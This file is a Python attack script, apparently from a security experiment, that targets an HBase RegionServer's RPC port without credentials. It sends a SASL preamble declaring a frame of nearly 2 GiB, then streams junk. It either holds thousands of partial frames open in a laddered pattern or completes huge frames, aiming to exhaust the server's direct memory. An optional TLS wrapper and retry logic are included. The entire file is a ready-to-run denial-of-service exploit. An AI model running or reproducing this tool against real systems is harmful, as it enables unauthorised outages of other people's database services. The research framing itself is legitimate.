#!/usr/bin/env python3
"""OOM-exp hbase:U12 RPC-TLS attacker: a copy of the case harness's u12_attacker.py (sha256 c3ae91ea…, unchanged
otherwise) with TLS added (Python ssl, stdlib only) for experiments/OOM-exp/hbase/rpc-tls/README.md.
Added: --tls none|cert|nocert (+ --ca, --cert, --key, --sni): with cert/nocert every connection is wrapped in TLS
  (server verified against --ca and --sni; 'cert' presents --cert/--key, 'nocert' presents none) BEFORE the preamble;
  a handshake failure is logged as state 'tls-handshake-failed' with the SSL error. A TLS handshake that completes is
  logged as 'PHASE TLS-OK idx version cipher'.
  --attempts N --attempt-period P (complete mode, k=1 only): if the connection fails (connect, handshake, or the send of
  the DECL-1 body), retry up to N attempts in all, one every P s; the first attempt that stalls at DECL-1 is completed.
  hold mode is refused with --tls != none (MSG_PEEK liveness is not available on ssl sockets; not used by this run).
The original docstring follows.

OOM-exp hbase:U12 attacker (design §2.5/§2.8). Python 3 stdlib only, raw TCP, NO credentials.

Every connection: connect, send the 6-byte preamble b'HBas' + [0, AUTH] (81 GSSAPI by default; 82 DIGEST; 80 SIMPLE in
the C-D control), then the 4-byte big-endian SASL frame length DECL (default 2,147,483,632 = 0x7FFFFFF0), then junk.

mode hold (T-D, C-D, I-D): every connection streams G bytes of the frame body (G < DECL, so the frame never completes),
  then stops sending and keeps the socket open; 0.5 s later liveness = recv(1, MSG_PEEK|MSG_DONTWAIT): b''/ECONNRESET/any
  reply byte = refused by the server (A2), EAGAIN = held.
  BULK   G = DECL - 1 MiB, W_bulk parallel workers; stops launching at the first refusal (or --bulk-fixed attempts).
  LADDER rungs G = 1 GiB, 512, 256, 64, 16, 4, 1 MiB, 256, 64, 16 KiB; G >= 64 MiB: 1 worker, rung ends after 2
         consecutive refusals; G < 64 MiB: 16 workers, rung ends after E consecutive refusals (E = event loops).
         A rung also ends at --rung-max s (safety, default 600) or when open connections reach --cmax; the whole
         ladder at --ladder-max s.
  HOLD   --hold s (180); every 15 s re-check every held socket; if any was closed by the server since the last tick,
         re-run the ladder from 16 MiB down (top-up) inside the window. Then close every socket.
mode complete (T-H, C-H, I-H): --k connections each send DECL-1 bytes (in parallel), then all send their last byte
  together (barrier); the frame completes on the server. Each socket then waits up to --wait s for the server's reply
  or close. --repeat runs the whole thing that many times one after another (C-H: 8 x 256 MiB frames).
--dry-run prints the plan and exits without connecting.

Log (tab separated, epoch ms): CONN idx phase G decl sent t_connect t_sent state t_closed err
                               PHASE name t detail ; REPLY idx t nbytes strings ; SUMMARY t detail
"""
import argparse, os, resource, socket, ssl, sys, threading, time

KiB, MiB, GiB = 1 << 10, 1 << 20, 1 << 30
DECL_MAX = 0x7FFFFFF0            # 2,147,483,632 (frameLength = DECL + 4 <= Integer.MAX_VALUE)
JUNK = bytes((i * 131 + 7) & 0xFF for i in range(MiB))
RUNGS = [GiB, 512 * MiB, 256 * MiB, 64 * MiB, 16 * MiB, 4 * MiB, MiB, 256 * KiB, 64 * KiB, 16 * KiB]
TOPUP = [16 * MiB, 4 * MiB, MiB, 256 * KiB, 64 * KiB, 16 * KiB]


def now():
    return int(time.time() * 1000)


class A:
    def __init__(self, a):
        self.a = a
        self.lk = threading.Lock()
        self.log = open(a.log, 'a', buffering=1) if a.log else sys.stdout
        self.idx = 0
        self.held = []
        self.closed_since_tick = 0
        self.opened = 0
        self.ctx = None
        if a.tls != 'none':
            c = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            c.load_verify_locations(a.ca)
            c.check_hostname = True
            if a.tls == 'cert':
                c.load_cert_chain(a.cert, a.key)
            self.ctx = c

    def P(self, *f):
        with self.lk:
            self.log.write('\t'.join(str(x) for x in f) + '\n')

    def phase(self, n, d=''):
        self.P('PHASE', n, now(), d)

    @staticmethod
    def alive(s):
        # A2 (stage 2, 2026-12-10): a stalled pre-auth frame gets no reply while the server holds it; any readable byte
        # is the server's error reply sent before its close (OutOfDirectMemoryError -> SASL error), so data = not held.
        # Before A2 a peeked reply byte counted as "held" (T-D-S-1 attempt 1: 14,644 "held" 4-MiB stalls, 12 open on the RS).
        try:
            s.recv(1, socket.MSG_PEEK | socket.MSG_DONTWAIT)
            return False
        except BlockingIOError:
            return True
        except OSError:
            return False

    def conn(self, G, phase, last_byte=None):
        """Open one connection, send preamble + DECL + G body bytes. Returns (sock|None, state, rec)."""
        a = self.a
        with self.lk:
            self.idx += 1
            self.opened += 1
            i = self.idx
        rec = {'i': i, 'phase': phase, 'G': G, 'sent': 0, 'tc': now(), 'ts': 0, 'tcl': '', 'err': ''}
        try:
            s = socket.create_connection((a.host, a.port), timeout=60)
            s.settimeout(None)
        except OSError as e:
            rec['ts'], rec['err'] = now(), repr(e)[:80]
            self.wc(rec, 'connect-failed')
            return None, 'connect-failed', rec
        if self.ctx is not None:
            try:
                s.settimeout(60)
                s = self.ctx.wrap_socket(s, server_hostname=a.sni or a.host)
                s.settimeout(None)
                self.P('PHASE', 'TLS-OK', now(), f'idx={i} {s.version()} {s.cipher()[0]} peer_cn='
                       f'{dict(x[0] for x in s.getpeercert().get("subject", ()))}')
            except (OSError, ssl.SSLError, ValueError) as e:
                rec['ts'] = rec['tcl'] = now()
                rec['err'] = repr(e)[:160]
                self.wc(rec, 'tls-handshake-failed')
                try:
                    s.close()
                except OSError:
                    pass
                return None, 'tls-handshake-failed', rec
        try:
            s.sendall(b'HBas' + bytes([0, a.auth]) + a.decl.to_bytes(4, 'big'))
            todo, mv = G, memoryview(JUNK)
            while todo > 0:
                n = min(todo, MiB)
                s.sendall(mv[:n])
                rec['sent'] += n
                todo -= n
        except OSError as e:
            rec['ts'] = rec['tcl'] = now()
            rec['err'] = repr(e)[:80]
            self.wc(rec, 'closed-during-send')
            try:
                s.close()
            except OSError:
                pass
            return None, 'closed-during-send', rec
        rec['ts'] = now()
        return s, 'sent', rec

    def wc(self, r, state):
        self.P('CONN', r['i'], r['phase'], r['G'], self.a.decl, r['sent'], r['tc'], r['ts'], state, r['tcl'], r['err'])

    def stall_one(self, G, phase):
        s, st, rec = self.conn(G, phase)
        if s is None:
            return False
        time.sleep(0.5)
        if self.alive(s):
            with self.lk:
                self.held.append((s, rec))
            self.wc(rec, 'held')
            return True
        rec['tcl'] = now()
        self.wc(rec, 'closed-after')
        try:
            s.close()
        except OSError:
            pass
        return False

    def refresh(self):
        with self.lk:
            hs = list(self.held)
        keep, gone = [], []
        for s, r in hs:
            (keep if self.alive(s) else gone).append((s, r))
        for s, r in gone:
            r['tcl'] = now()
            self.wc(r, 'closed-later')
            try:
                s.close()
            except OSError:
                pass
        with self.lk:
            gs = set(id(x[0]) for x in gone)
            self.held = [x for x in self.held if id(x[0]) not in gs]
            self.closed_since_tick += len(gone)
            return len(self.held)

    def rung(self, G, workers, stop_consec, deadline, tag, max_attempts=None):
        st = {'consec': 0, 'n': 0, 'held': 0, 'why': '', 'stop': False}
        t0 = time.time()

        def w():
            while True:
                with self.lk:
                    if st['stop']:
                        return
                    if max_attempts is not None and st['n'] >= max_attempts:
                        st['stop'], st['why'] = True, st['why'] or 'attempts'
                        return
                    if time.time() >= deadline:
                        st['stop'], st['why'] = True, st['why'] or 'deadline'
                        return
                    if time.time() - t0 >= self.a.rung_max:
                        st['stop'], st['why'] = True, st['why'] or 'rung-max'
                        return
                    if len(self.held) >= self.a.cmax:
                        st['stop'], st['why'] = True, st['why'] or 'cmax'
                        return
                    st['n'] += 1
                ok = self.stall_one(G, f'{tag}-{G}')
                with self.lk:
                    if ok:
                        st['consec'] = 0
                        st['held'] += 1
                    else:
                        st['consec'] += 1
                        if max_attempts is None and st['consec'] >= stop_consec:
                            st['stop'], st['why'] = True, st['why'] or f'{stop_consec}-consecutive-refused'
        ts = [threading.Thread(target=w, daemon=True) for _ in range(workers)]
        for t in ts:
            t.start()
        for t in ts:
            t.join()
        self.phase('RUNG-END', f'{tag} G={G} tried={st["n"]} held_new={st["held"]} why={st["why"]} held_total={len(self.held)} t={int(time.time()-t0)}s')
        return st['why']

    def ladder(self, rungs, deadline, tag):
        for G in rungs:
            big = G >= 64 * MiB
            why = self.rung(G, 1 if big else 16, 2 if big else self.a.eloops, deadline, tag)
            if why in ('cmax', 'deadline'):
                return why
            self.refresh()
        return ''

    def hold_mode(self):
        a = self.a
        t_end_ladder = time.time() + a.ladder_max
        Gb = a.decl - MiB
        self.phase('BULK-START', f'G={Gb} workers={a.bulk_workers} fixed={a.bulk_fixed}')
        if a.bulk_fixed:
            self.rung(Gb, a.bulk_workers, 1, t_end_ladder, 'bulk', max_attempts=a.bulk_fixed)
        else:
            self.rung(Gb, a.bulk_workers, 1, t_end_ladder, 'bulk')
        self.refresh()
        self.phase('BULK-END', f'held={len(self.held)}')
        self.phase('LADDER-START')
        self.ladder(RUNGS, t_end_ladder, 'ladder')
        self.refresh()
        self.phase('LADDER-END', f'held={len(self.held)} held_bytes={sum(r["sent"] for _, r in self.held)}')
        t_h = time.time()
        end = t_h + a.hold
        self.closed_since_tick = 0
        self.phase('HOLD-START', f'held={len(self.held)} held_bytes={sum(r["sent"] for _, r in self.held)}')
        tick = t_h
        while tick + 15 <= end:
            tick += 15
            while time.time() < tick:
                time.sleep(min(0.5, max(0.0, tick - time.time())))
            self.refresh()
            with self.lk:
                nc, self.closed_since_tick = self.closed_since_tick, 0
            self.phase('HOLD-TICK', f'held={len(self.held)} closed_since_last={nc}')
            if nc > 0 and a.auth != 80:
                self.ladder(TOPUP, end, 'topup')
        while time.time() < end:
            time.sleep(min(0.5, end - time.time()))
        self.refresh()
        self.phase('HOLD-END', f'held={len(self.held)} held_bytes={sum(r["sent"] for _, r in self.held)}')
        for s, _ in self.held:
            try:
                s.close()
            except OSError:
                pass
        self.phase('CLOSED-ALL', f'n={len(self.held)}')

    def complete_mode(self):
        a = self.a
        for rep in range(a.repeat):
            self.phase('COMPLETE-START', f'rep={rep} k={a.k} decl={a.decl}')
            socks = [None] * a.k
            bar = threading.Barrier(a.k + 1)

            def w(j):
                s, st, rec = self.conn(a.decl - 1, f'complete{rep}')
                n_att = 1
                while s is None and a.k == 1 and n_att < a.attempts:   # RPC-TLS addition: retries
                    time.sleep(a.attempt_period)
                    s, st, rec = self.conn(a.decl - 1, f'complete{rep}')
                    n_att += 1
                self.phase('ATTEMPTS', f'rep={rep} j={j} attempts={n_att} through={s is not None}')
                socks[j] = (s, rec)
                if s is not None:
                    self.wc(rec, 'stalled-at-decl-1')
                try:
                    bar.wait(timeout=a.ladder_max)
                except threading.BrokenBarrierError:
                    return
                if s is None:
                    return
                try:
                    s.sendall(JUNK[:1])
                    rec['sent'] += 1
                    rec['ts'] = now()
                    self.wc(rec, 'last-byte-sent')
                except OSError as e:
                    rec['err'] = repr(e)[:80]
                    self.wc(rec, 'last-byte-failed')
            ts = [threading.Thread(target=w, args=(j,), daemon=True) for j in range(a.k)]
            for t in ts:
                t.start()
            try:
                bar.wait(timeout=a.ladder_max)
            except threading.BrokenBarrierError:
                self.phase('BARRIER-BROKEN')
            t_last = now()
            self.phase('LAST-BYTES', f'rep={rep} t={t_last}')
            for t in ts:
                t.join()
            for j, x in enumerate(socks):
                if not x or x[0] is None:
                    continue
                s, rec = x
                s.settimeout(1.0)
                buf, closed, t0 = b'', False, time.time()
                while time.time() - t0 < a.wait:
                    try:
                        d = s.recv(65536)
                    except socket.timeout:
                        continue
                    except OSError:
                        closed = True
                        break
                    if not d:
                        closed = True
                        break
                    buf += d
                import re
                strs = ' | '.join(m.decode()[:120] for m in re.findall(rb'[ -~]{6,}', buf)[:4])
                self.P('REPLY', rec['i'], now(), len(buf), f'closed={closed} ' + strs)
                try:
                    s.close()
                except OSError:
                    pass
            self.phase('COMPLETE-END', f'rep={rep}')

    def run(self):
        a = self.a
        self.phase('START', ' '.join(f'{k}={v}' for k, v in sorted(vars(a).items()) if k != 'log') +
                   f' nofile={resource.getrlimit(resource.RLIMIT_NOFILE)}')
        if a.mode == 'hold':
            self.hold_mode()
        else:
            self.complete_mode()
        self.P('SUMMARY', now(), f'opened={self.opened}')


def main():
    soft, hard = resource.getrlimit(resource.RLIMIT_NOFILE)
    resource.setrlimit(resource.RLIMIT_NOFILE, (hard, hard))
    p = argparse.ArgumentParser()
    p.add_argument('--host', required=True)
    p.add_argument('--port', type=int, default=16020)
    p.add_argument('--mode', choices=['hold', 'complete'], required=True)
    p.add_argument('--auth', type=int, default=81)
    p.add_argument('--decl', type=int, default=DECL_MAX)
    p.add_argument('--bulk-workers', type=int, default=4)
    p.add_argument('--bulk-fixed', type=int, default=0)
    p.add_argument('--eloops', type=int, default=64)
    p.add_argument('--cmax', type=int, default=20000)
    p.add_argument('--rung-max', type=int, default=600)
    p.add_argument('--ladder-max', type=int, default=1800)
    p.add_argument('--hold', type=int, default=180)
    p.add_argument('--k', type=int, default=1)
    p.add_argument('--repeat', type=int, default=1)
    p.add_argument('--wait', type=float, default=60)
    p.add_argument('--log', default='')
    p.add_argument('--dry-run', action='store_true')
    p.add_argument('--tls', choices=['none', 'cert', 'nocert'], default='none')
    p.add_argument('--ca', default='')
    p.add_argument('--cert', default='')
    p.add_argument('--key', default='')
    p.add_argument('--sni', default='')
    p.add_argument('--attempts', type=int, default=1)
    p.add_argument('--attempt-period', type=float, default=2.0)
    a = p.parse_args()
    if a.tls != 'none' and a.mode == 'hold':
        sys.exit('hold mode over TLS is not supported (MSG_PEEK liveness)')
    if not (0 < a.decl <= DECL_MAX):
        sys.exit('decl out of range')
    if a.dry_run:
        print(f'PLAN mode={a.mode} auth={a.auth} decl={a.decl} host={a.host}:{a.port}')
        if a.mode == 'hold':
            print(f'  bulk G={a.decl - MiB} workers={a.bulk_workers} fixed={a.bulk_fixed or "until first refusal"}')
            for G in RUNGS:
                big = G >= 64 * MiB
                print(f'  rung G={G} workers={1 if big else 16} stop={2 if big else a.eloops} consecutive refusals')
            print(f'  hold {a.hold}s, top-up rungs {TOPUP}; cmax={a.cmax} rung-max={a.rung_max}s ladder-max={a.ladder_max}s')
        else:
            print(f'  {a.repeat} x [{a.k} connections x {a.decl - 1} B, then 1 last byte each together; wait {a.wait}s]')
        return
    A(a).run()


if __name__ == '__main__':
    main()
